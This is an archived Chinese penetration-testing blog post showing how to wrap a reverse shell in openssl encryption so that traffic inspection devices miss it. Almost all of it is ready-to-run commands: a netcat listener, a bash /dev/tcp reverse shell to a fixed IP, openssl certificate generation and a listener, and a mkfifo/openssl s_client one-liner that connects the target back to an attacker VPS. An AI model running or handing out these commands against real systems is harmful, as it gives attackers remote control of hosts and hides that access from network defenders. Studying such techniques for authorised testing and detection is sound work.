---
title: Encrypt Reverse Shell | Y4er
author: Y4er
blog_name: Y4er's Blog
blog_url: https://y4er.com/
source_url: https://y4er.com/posts/encrypt-reverse-shell
published_at: '2019-08-26'
archived_at: '2026-12-29'
category: 03-binary-reverse
tags:
- reverse
- shell
summary: 在我们实际的渗透测试过程中，总是有各种各样的流量审查设备挡住我们通往system的道路，尤其是在反弹shell的时候，明文传输的shell总是容易断，那么本文介绍一种利用openssl反弹流量加密的shell来绕过流量审查设备。
license: 版权归原作者所有
content_hash: sha256:df80908e90a0b8a0ebca70ccc5c2667e067c9e534d6f2e4cfbb4384b83232200
---

> **原文标题**：Encrypt Reverse Shell | Y4er
> **作者 / 博客**：Y4er（[Y4er's Blog](https://y4er.com/)）
> **原文链接**：<https://y4er.com/posts/encrypt-reverse-shell>
> **发布日期**：2019-08-26 ｜ **归档日期**：2026-12-29
> **版权声明**：本文归档仅用于网络安全技术学习与防原链接失效备份，版权归原作者所有。如原作者不希望被收录，请提交 Issue，我们将第一时间移除。

---

[← 全部文章](/posts/)

[渗透测试](/categories/%E6%B8%97%E9%80%8F%E6%B5%8B%E8%AF%95/)

# Encrypt Reverse Shell

在我们实际的渗透测试过程中，总是有各种各样的流量审查设备挡住我们通往system的道路，尤其是在反弹shell的时候，明文传输的shell总是容易断，那么本文介绍一种利用openssl反弹流量加密的shell来绕过流量审查设备。

Y4er2019年8月26日1 分钟阅读

[#reverse](/tags/reverse/)[#shell](/tags/shell/)

文章目录

[常规bash反弹](#常规bash反弹)[openssl加密传输](#openssl加密传输)[参考链接](#参考链接)

利用openssl加密你的shell

在我们实际的渗透测试过程中，总是有各种各样的流量审查设备挡住我们通往system的道路，尤其是在反弹shell的时候，明文传输的shell总是容易断，那么本文介绍一种利用openssl反弹流量加密的shell来绕过流量审查设备。

## 常规bash反弹

vps执行 `nc -lvvp 4444`

目标主机执行 `bash -i >& /dev/tcp/172.16.1.1/4444 0>&1`

![20190826131727](./images/01.webp)

流量明文传输，很容易被拦截。

## openssl加密传输

第一步，在vps上生成SSL证书的公钥/私钥对

```bash
openssl req -x509 -newkey rsa:4096 -keyout key.pem -out cert.pem -days 365 -nodes
```

第二步，在VPS监听反弹shell

```bash
openssl s_server -quiet -key key.pem -cert cert.pem -port 4433
```

第三步，在目标上用openssl加密反弹shell的流量

```bash
mkfifo /tmp/s;/bin/bash -i < /tmp/s 2>&1|openssl s_client -quiet -connect vps:443 > /tmp/s;rm /tmp/s
```

![20190826132310](./images/02.webp)

流量已经被加密。

## 参考链接

1. <https://www.t00ls.net/articles-52477.html>
2. <https://www.freebuf.com/vuls/211847.html>
3. <https://www.cnblogs.com/heycomputer/articles/10697865.html>

**文笔垃圾，措辞轻浮，内容浅显，操作生疏。不足之处欢迎大师傅们指点和纠正，感激不尽。**

[← 上一篇**Nginx Lua Backdoor**](/posts/nginx-lua-backdoor/)

[下一篇 →**一道题引发的无列名注入**](/posts/no-column-name-injection/)

Continue reading

## 相关文章

[渗透测试](/categories/%E6%B8%97%E9%80%8F%E6%B5%8B%E8%AF%95/)2022年8月24日1 分钟阅读

## [Tomcat Upgrade Memshell](/posts/tomcat-upgrade-memshell/)

需要加一个Upgrade等于hello的头，并且Connection要为Upgrade。

[#Tomcat](/tags/Tomcat/)[#Java](/tags/Java/)[#shell](/tags/shell/)

[→](/posts/tomcat-upgrade-memshell/)

[渗透测试](/categories/%E6%B8%97%E9%80%8F%E6%B5%8B%E8%AF%95/)2019年7月19日9 分钟阅读

## [渗透测试中弹shell的多种方式及bypass](/posts/reverse-shell-bypass/)

在我们渗透测试的过程中，最常用的就是基于tcp/udp协议反弹一个shell，也就是反向连接。

[#shell](/tags/shell/)

[→](/posts/reverse-shell-bypass/)

[渗透测试](/categories/%E6%B8%97%E9%80%8F%E6%B5%8B%E8%AF%95/)2019年5月23日2 分钟阅读

## [一句话下载姿势总结](/posts/download-shell/)

在上一篇文章中，提到了下载shell的一些姿势，我们这篇文章来深入探究下。

[#shell](/tags/shell/)[#download](/tags/download/)

[→](/posts/download-shell/)
